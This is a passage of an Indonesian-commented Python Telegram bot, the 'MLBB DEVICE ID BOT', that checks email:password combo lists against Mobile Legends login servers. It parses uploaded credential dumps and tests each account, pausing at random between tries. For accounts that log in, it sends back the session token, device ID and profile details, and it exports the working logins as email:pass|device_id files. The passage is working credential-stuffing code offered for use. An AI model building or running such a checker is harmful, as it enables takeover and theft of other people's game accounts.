        "locked":  "🔒 LOCKED (ke Device ID lain)",
        "captcha": "🛑 CAPTCHA (gagal lewati slider)",
        "invalid": "❌ INVALID",
    }.get(st, "❓ %s" % st)

    lines = ["%s" % head, "📧 %s" % r.get("email"), ""]
    lines.append("📱 Device ID: %s" % (r.get("display_device_id")
                                      or r.get("device_id") or "-"))
    if r.get("device_id_server") and r.get("device_id_server") != r.get("device_id"):
        lines.append("   (dipakai login: %s)" % r.get("device_id"))

    if r.get("token"):
        lines.append("🎫 Token: %s" % r.get("token"))

    p = r.get("profile") or {}
    if p:
        lines.append("")
        lines.append("👤 Nick   : %s" % p.get("nickname", "-"))
        lines.append("📊 Level  : %s" % p.get("level", "-"))
        lines.append("🏆 Rank   : %s (%s pts)" % (p.get("tier", "-"), p.get("rank_point", "-")))
        lines.append("🌍 Server : %s / %s" % (p.get("server_id", "-"), p.get("country", "-")))
        if p.get("hero_count", "-") not in ("-", None):
            lines.append("🦸 Hero   : %s | Skin: %s" % (p.get("hero_count"), p.get("skin_count", "-")))
        if p.get("created_at", "-") not in ("-", None):
            lines.append("📅 Dibuat : %s" % p.get("created_at"))
        if p.get("last_login", "-") not in ("-", None):
            lines.append("🕒 Login  : %s" % p.get("last_login"))
        top = p.get("top5_heroes") or []
        if top and top[0].get("hero") != "-":
            lines.append("🔥 Top hero: " + ", ".join(
                "%s(%s)" % (h["hero"], h["power"]) for h in top))
    elif st in SUCCESS_STATUS:
        lines.append("⚠️ Token dapat, tapi profil tidak terbaca (cek PROFILE_PATHS).")

    if r.get("msg"):
        lines.append("")
        lines.append("ℹ️ %s (code %s)" % (r.get("msg"), r.get("code")))
    return "\n".join(lines)


# =====================================================================
# ===========================  BATCH JOB  ============================
# =====================================================================

class Job(object):
    def __init__(self, chat_id, accounts, out_name=None):
        self.chat_id = chat_id
        self.accounts = accounts
        self.out_name = out_name
        self.stop = threading.Event()
        self.done = 0
        self.valid = 0
        self.failed = 0
        self.skipped = 0
        self.started = time.time()
        self.rows = []


JOB = {"current": None}
JOB_LOCK = threading.Lock()


def job_running():
    j = JOB.get("current")
    return bool(j and not j.stop.is_set() and not j_finished(j))


def j_finished(j):
    return j is not None and j.done >= len(j.accounts)


def run_job(tg, job):
    """Worker batch: cek akun satu-satu dengan delay 4-8 detik."""
    job_id = None
    try:
        total = len(job.accounts)
        skip_set = load_done()

        head = tg.send(job.chat_id,
                       "🚀 Mulai cek %d akun\n⏱️ Delay %.0f-%.0f detik antar akun\n"
                       "Device ID: %s" % (
                           total, DELAY_MIN, DELAY_MAX,
                           "fix (%s)" % FIXED_DEVICE_ID[:18] + "..." if FIXED_DEVICE_ID
                           else "acak per akun"))
        job_id = ((head.get("result") or {}).get("message_id"))

        for idx, acc in enumerate(job.accounts, 1):
            if job.stop.is_set():
                break

            email, password = acc["email"], acc["password"]

            if email.lower() in skip_set:
                job.skipped += 1
                job.done += 1
                continue

            try:
                r = check_one(email, password, acc.get("device_id"))
            except Exception as e:
                log("check crash", email, e)
                r = {"email": email, "password": password, "status": "invalid",
                     "code": -1, "msg": "error: %s" % e,
                     "device_id": "-", "display_device_id": "-",
                     "token": None, "profile": None}

            save_result(r)
            append_done(email)
            job.rows.append(r)
            job.done += 1

            if r["status"] in SUCCESS_STATUS:
                job.valid += 1
                # akun valid langsung dikirim satu-satu (device id-nya!)
                tg.send(job.chat_id, fmt_one(r))
            else:
                job.failed += 1

            if idx % PROGRESS_EVERY == 0 or idx == total:
                if job_id:
                    tg.edit(job.chat_id, job_id,
                            "⏳ Progres %d/%d\n✅ valid: %d\n❌ gagal: %d\n"
                            "⏭️ dilewati: %d\n⏱️ %.0f detik" % (
                                job.done, total, job.valid, job.failed,
                                job.skipped, time.time() - job.started))

            if idx < total and not job.stop.is_set():
                time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))

        # ---- file hasil ----
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        txt_path = os.path.join(OUT_DIR, job.out_name or ("valid_%s.txt" % stamp))
        with open(txt_path, "w", encoding="utf-8") as f:
            for r in job.rows:
                if r["status"] in SUCCESS_STATUS:
                    f.write("%s:%s|%s\n" % (r["email"], r["password"],
                                            r.get("display_device_id") or "-"))

        json_path = os.path.join(OUT_DIR, "detail_%s.json" % stamp)
        with open(json_path, "w", encoding="utf-8") as f:
            json.dump(job.rows, f, ensure_ascii=False, indent=2)

        status = "⏹️ Dihentikan" if job.stop.is_set() else "✅ Selesai"
        summary = ("%s\n\nTotal       : %d\n✅ Valid    : %d\n❌ Gagal    : %d\n"
                   "⏭️ Dilewati : %d\n⏱️ Waktu    : %.0f detik" % (
                       status, job.done, job.valid, job.failed, job.skipped,
                       time.time() - job.started))
        tg.send(job.chat_id, summary)

        if job.rows:
            tg.send_doc(job.chat_id, txt_path,
                        caption="Hasil (email:pass|device_id) - %d akun" % len(job.rows))
            tg.send_doc(job.chat_id, json_path, caption="Detail lengkap (JSON)")
    except Exception:
        log("job error:\n" + traceback.format_exc())
        try:
            tg.send(job.chat_id, "❌ Job berhenti karena error internal. Cek data/bot.log")
        except Exception:
            pass
    finally:
        with JOB_LOCK:
            if JOB.get("current") is job:
                JOB["current"] = None


# =====================================================================
# ==========================  TELEGRAM  ==============================
# =====================================================================

class TG(object):
    def __init__(self, token):
        self.token = token
        self.base = "https://api.telegram.org/bot%s/" % token
        self.s = requests.Session()

    def call(self, method, **params):
        try:
            r = self.s.post(self.base + method, data=params, timeout=65)
            return r.json()
        except Exception as e:
            log("tg call error", method, e)
            return {}

    def send(self, chat_id, text, reply_markup=None):
        p = {"chat_id": chat_id, "text": text, "disable_web_page_preview": "true"}
        if reply_markup:
            p["reply_markup"] = json.dumps(reply_markup)
        return self.call("sendMessage", **p)

    def edit(self, chat_id, message_id, text):
        return self.call("editMessageText", chat_id=chat_id,
                         message_id=message_id, text=text)

    def send_doc(self, chat_id, path, caption=""):
        try:
            with open(path, "rb") as f:
                r = self.s.post(
                    self.base + "sendDocument",
                    data={"chat_id": chat_id, "caption": caption},
                    files={"document": (os.path.basename(path), f)},
                    timeout=300)
            return r.json()
        except Exception as e:
            log("send_doc error", e)
            return {}

    def get_file(self, file_id, dest_path):
        j = self.call("getFile", file_id=file_id)
        fp = ((j.get("result") or {}).get("file_path"))
        if not fp:
            return None
        url = "https://api.telegram.org/file/bot%s/%s" % (self.token, fp)
        try:
            with requests.get(url, stream=True, timeout=180) as r:
                r.raise_for_status()
                with open(dest_path, "wb") as f:
                    for chunk in r.iter_content(65536):
                        if chunk:
                            f.write(chunk)
            return dest_path
        except Exception as e:
            log("download error", e)
            return None

    def answer_cb(self, cb_id, text=""):
        return self.call("answerCallbackQuery", callback_query_id=cb_id, text=text)


HELP_TEXT = (
    "🤖 MLBB DEVICE ID BOT\n"
    "━━━━━━━━━━━━━━━━━━━━\n"
    "Cek email:pass ke server ML, dan kalau akunnya VALID bot kirim\n"
    "Device ID + token + profil akunnya.\n\n"
    "📌 CARA CEK 1 AKUN\n"
    "kirim aja: email@domain.com:password\n"
    "atau: email@domain.com|password\n\n"
    "📌 CEK BANYAK AKUN\n"
    "kirim file .txt (format email:pass atau format blok checker).\n"
    "Bot download sendiri, parse, buang duplikat, lalu cek satu-satu.\n\n"
    "📌 DEVICE ID\n"
    "/setdev and_xxxx...   pakai device id pilihan kamu\n"
    "/mydev                lihat device id yang dipakai sekarang\n"
    "/resetdev             balik ke acak per akun\n"
    "/dev and_xxxx...      cek format device id (tanpa login)\n\n"
    "📌 HASIL\n"
    "/status   progres job\n"
    "/stop     hentikan job\n"
    "/valid    daftar akun valid + device id\n"
    "/hasil    export semua hasil (JSON)\n"
    "/stats    ringkasan database\n\n"
    "⚙️ Format device id: %s" % DEVICE_ID_STYLE
)


class Bot(object):
    def __init__(self, token):
        self.tg = TG(token)
        self.offset = 0

    # ---------------- helpers ----------------
    def allowed(self, uid):
        if ALLOW_ALL_USERS:
            return True
        return uid in ADMIN_IDS

    def user_dev_key(self, uid):
        return "dev:%s" % uid

    def get_user_dev(self, uid):
        return get_setting(self.user_dev_key(uid)) or FIXED_DEVICE_ID or None

    def start_job(self, chat_id, accounts, out_name=None):
        with JOB_LOCK:
            cur = JOB.get("current")
            if cur and not j_finished(cur) and not cur.stop.is_set():
                self.tg.send(chat_id, "⚠️ Masih ada job jalan (%d/%d). Ketik /stop dulu."
                             % (cur.done, len(cur.accounts)))
                return False
            job = Job(chat_id, accounts, out_name)
            JOB["current"] = job
        t = threading.Thread(target=run_job, args=(self.tg, job), daemon=True)
        t.start()
        return True

    # ---------------- command ----------------
    def handle_cmd(self, msg, chat_id, uid, text):
        parts = text.split(None, 1)
        cmd = parts[0].split("@")[0].lower()
        arg = parts[1].strip() if len(parts) > 1 else ""

        if cmd in ("/start", "/help"):
            self.tg.send(chat_id, HELP_TEXT)
            return

        if not self.allowed(uid):
            self.tg.send(chat_id, "⛔ Bot ini private. Minta admin tambahkan ID kamu: %s" % uid)
            return

        if cmd == "/dev":
            dev = arg or ""
            if not dev:
                self.tg.send(chat_id, "Pakai: /dev and_xxxx...-xxxx-xxxx-xxxx-xxxx")
                return
            i = device_report(dev)
            rows = q("SELECT email,status,ts FROM results WHERE device_id=? OR "
                     "profile LIKE ? ORDER BY id DESC LIMIT 5", (dev, "%" + dev + "%"))
            lines = [
                "🔎 CEK DEVICE ID",
                "",
                "ID      : %s" % i["id"],
                "Panjang : %d karakter" % i["len"],
                "Format  : %s" % i["shape"],
                "Prefix  : %s" % ("and_ ✅" if i["prefix_and"] else "tidak ada"),
                "Hex     : %d karakter" % i["hex_count"],
                "Ekor    : %s" % i["uuid_tail"],
                "Status  : %s" % ("✅ format sah" if i["ok"] else "⚠️ " + i["note"]),
                "",
                "Catatan: format sah ≠ terdaftar di server. Yang menentukan"
                " valid/tidaknya binding adalah server Moonton saat login.",
            ]
            if rows:
                lines.append("")
                lines.append("📚 Pernah muncul di database:")
                for r in rows:
                    lines.append("  %s (%s)" % (r["email"], r["status"]))
            self.tg.send(chat_id, "\n".join(lines))
            return

        if cmd == "/setdev":
            dev = arg.strip()
            if not re.fullmatch(r"and_[0-9a-fA-F]{20,}-[0-9a-fA-F\-]+|[0-9a-fA-F]{32}", dev):
                self.tg.send(chat_id, "Format tidak sah. Contoh:\n"
                                       "/setdev and_f28d6146...-8868-4e4c-b679-bbcd66968994")
                return
            set_setting(self.user_dev_key(uid), dev)
            self.tg.send(chat_id, "✅ Device ID diset:\n%s\n\nDipakai untuk semua cek berikutnya."
                         % dev)
            return

        if cmd == "/mydev":
            d = self.get_user_dev(uid)
            if d:
                self.tg.send(chat_id, "📱 Device ID aktif:\n%s" % d)
            else:
                self.tg.send(chat_id, "📱 Mode: acak per akun (format %s)" % DEVICE_ID_STYLE)
            return

        if cmd == "/resetdev":
            set_setting(self.user_dev_key(uid), None)
            self.tg.send(chat_id, "✅ Balik ke device id acak per akun.")
            return

        if cmd == "/status":
            j = JOB.get("current")
            if not j:
                self.tg.send(chat_id, "Tidak ada job jalan.")
                return
            self.tg.send(chat_id, "⏳ %d/%d selesai\n✅ valid: %d\n❌ gagal: %d\n"
                                   "⏭️ dilewati: %d\n⏱️ %.0f detik" % (
                                       j.done, len(j.accounts), j.valid, j.failed,
                                       j.skipped, time.time() - j.started))
            return

        if cmd == "/stop":
            j = JOB.get("current")
            if not j:
                self.tg.send(chat_id, "Tidak ada job jalan.")
                return
            j.stop.set()
            self.tg.send(chat_id, "⏹️ Stop diminta - job berhenti setelah akun yang sedang dicek.")
            return

        if cmd == "/valid":
            rows = q("SELECT email,password,device_id,status,nickname,level FROM results "
                     "WHERE status IN ('valid','v2l') ORDER BY id DESC LIMIT 50")
            if not rows:
                self.tg.send(chat_id, "Belum ada akun valid di database.")
                return
            lines = ["✅ AKUN VALID + DEVICE ID (%d terakhir)" % len(rows), ""]
            for r in rows:
                lines.append("📧 %s\n   🔑 %s\n   👤 %s | Lv %s | %s" % (
                    r["email"], r["device_id"], r["nickname"], r["level"], r["status"]))
            self.tg.send(chat_id, "\n".join(lines))
            return

        if cmd == "/hasil":
            rows = q("SELECT * FROM results ORDER BY id DESC")
            if not rows:
                self.tg.send(chat_id, "Database kosong.")
                return
            path = os.path.join(OUT_DIR, "hasil_%s.json" %
                                datetime.now().strftime("%Y%m%d_%H%M%S"))
            with open(path, "w", encoding="utf-8") as f:
                json.dump(rows, f, ensure_ascii=False, indent=2)
            self.tg.send_doc(chat_id, path, caption="%d baris hasil" % len(rows))
            return

        if cmd == "/stats":
            tot = q("SELECT COUNT(*) c FROM results")[0]["c"]
            val = q("SELECT COUNT(*) c FROM results WHERE status IN ('valid','v2l')")[0]["c"]
            lck = q("SELECT COUNT(*) c FROM results WHERE status='locked'")[0]["c"]
            self.tg.send(chat_id, "📊 DATABASE\n\nTotal    : %d\n✅ Valid  : %d\n"
                                   "🔒 Locked : %d\n❌ Gagal  : %d" % (
                                       tot, val, lck, tot - val - lck))
            return

        if cmd == "/cek":
            # /cek email:pass  atau  /cek <device id> email:pass
            acc = parse_single(arg)
            if not acc:
                self.tg.send(chat_id, "Format: /cek email@domain.com:password")
                return
            dev = find_device_in_text(arg) or self.get_user_dev(uid)
            self.do_single(chat_id, acc, dev)
            return

        self.tg.send(chat_id, "Perintah tidak dikenal. Ketik /help")

    def do_single(self, chat_id, acc, dev=None):
        self.tg.send(chat_id, "⏳ Cek %s ..." % acc["email"])
        try:
            r = check_one(acc["email"], acc["password"], dev)
        except Exception as e:
            log("single crash", e)
            self.tg.send(chat_id, "❌ Error: %s" % e)
            return
        save_result(r)
        append_done(acc["email"])
        self.tg.send(chat_id, fmt_one(r))

    # ---------------- text / document ----------------
    def handle_message(self, msg):
        chat_id = (msg.get("chat") or {}).get("id")
        uid = (msg.get("from") or {}).get("id")
        text = msg.get("text") or msg.get("caption") or ""

        # ---- dokumen .txt ----
        doc = msg.get("document")
        if doc:
            if not self.allowed(uid):
                self.tg.send(chat_id, "⛔ Bot ini private.")
                return
            name = doc.get("file_name") or "upload.txt"
            if not name.lower().endswith((".txt", ".csv", ".log")):
                self.tg.send(chat_id, "Kirim file .txt ya (hasil checker / email:pass).")
                return
            if (doc.get("file_size") or 0) > 40 * 1024 * 1024:
                self.tg.send(chat_id, "File kebesaran (maks 40 MB).")
                return
            dest = os.path.join(UPLOAD_DIR, "%s_%s" % (
                datetime.now().strftime("%Y%m%d_%H%M%S"), re.sub(r"[^\w\.\-]", "_", name)))
            self.tg.send(chat_id, "📥 Lagi download file...")
            if not self.tg.get_file(doc.get("file_id"), dest):
                self.tg.send(chat_id, "❌ Gagal download file dari Telegram.")
                return
            raw = ""
            for enc in ("utf-8", "utf-8-sig", "latin-1"):
                try:
                    with open(dest, "r", encoding=enc, errors="strict") as f:
                        raw = f.read()
                    break
                except Exception:
                    continue
            if not raw:
                self.tg.send(chat_id, "❌ File tidak bisa dibaca sebagai teks.")
                return

            accs = parse_upass(raw)
            if not accs:
                self.tg.send(chat_id, "❌ Tidak ada email:pass yang kebaca.\n"
                                       "Format yang didukung: email:pass, email|pass, "
                                       "atau format blok checker.")
                return

            dev = find_device_in_text(text) or self.get_user_dev(uid)
            for a in accs:
                a["device_id"] = dev
            self.tg.send(chat_id, "✅ %d akun kebaca (%d baris)\n📱 Device ID: %s\n"
                                   "Mulai cek..." % (
                                       len(accs), len(raw.splitlines()),
                                       dev or "acak per akun"))
            self.start_job(chat_id, accs)
            return

        if not text:
            return

        # ---- command ----
        if text.strip().startswith("/"):
            self.handle_cmd(msg, chat_id, uid, text.strip())
            return

        # ---- cek satu akun dari teks ----
        if not self.allowed(uid):
            self.tg.send(chat_id, "⛔ Bot ini private. ID kamu: %s" % uid)
            return

        acc = parse_single(text)
        if not acc:
            self.tg.send(chat_id, "Format salah.\nKirim: email@domain.com:password\n"
                                   "Atau kirim file .txt. Ketik /help.")
            return

        dev = find_device_in_text(text) or self.get_user_dev(uid)
        acc["device_id"] = dev
        self.do_single(chat_id, acc, dev)

    # ---------------- callback ----------------
    def handle_callback(self, cq):
        cb_id = cq.get("id")
        uid = (cq.get("from") or {}).get("id")
        msg = cq.get("message") or {}
        chat_id = (msg.get("chat") or {}).get("id")
        if not self.allowed(uid):
            self.tg.answer_cb(cb_id, "Bukan admin")
            return
        self.tg.answer_cb(cb_id, "Oke")

    # ---------------- loop ----------------
    def poll(self):
        me = self.tg.call("getMe")
        if not (me.get("ok")):
            log("token bot salah / tidak ada koneksi:", me)
            return
        log("bot jalan sebagai @%s" % ((me.get("result") or {}).get("username")))

        while True:
            try:
                r = self.tg.call("getUpdates", offset=self.offset, timeout=30,
                                 allowed_updates=json.dumps(["message", "callback_query"]))
                if not r.get("ok"):
                    log("getUpdates gagal:", r)
                    time.sleep(5)
                    continue
                for upd in r.get("result") or []:
                    self.offset = upd["update_id"] + 1
                    try:
                        if "message" in upd:
                            self.handle_message(upd["message"])
                        elif "callback_query" in upd:
                            self.handle_callback(upd["callback_query"])
                    except Exception:
                        log("handler error:\n" + traceback.format_exc())
                        try:
                            chat = (upd.get("message") or {}).get("chat") or {}
                            if chat.get("id"):
                                self.tg.send(chat["id"], "❌ Error internal. Cek data/bot.log")
                        except Exception:
                            pass
            except Exception:
                log("poll error:\n" + traceback.format_exc())
                time.sleep(5)


# =====================================================================
# =============================  MAIN  ===============================
# =====================================================================

def banner():
    print("""
=========================================================
  MLBB DEVICE ID BOT  -  cek email:pass  ->  Device ID
=========================================================
  Token  : %s
  Admin  : %s
  Device : %s
  DB     : %s
---------------------------------------------------------
  Ketik Ctrl+C untuk berhenti.
=========================================================
""" % (
        (BOT_TOKEN[:12] + "..." if BOT_TOKEN else "BELUM DIISI"),
        ADMIN_IDS, DEVICE_ID_STYLE, DB_PATH))


def main():
    init_db()
    if not BOT_TOKEN or "ISI_TOKEN" in BOT_TOKEN:
        print("⚠️  Isi BOT_TOKEN dulu di blok CONFIG paling atas.")
        sys.exit(1)
    banner()
    bot = Bot(BOT_TOKEN)
    try:
        bot.poll()
    except KeyboardInterrupt:
        print("\nberhenti.")


if __name__ == "__main__":
    main()
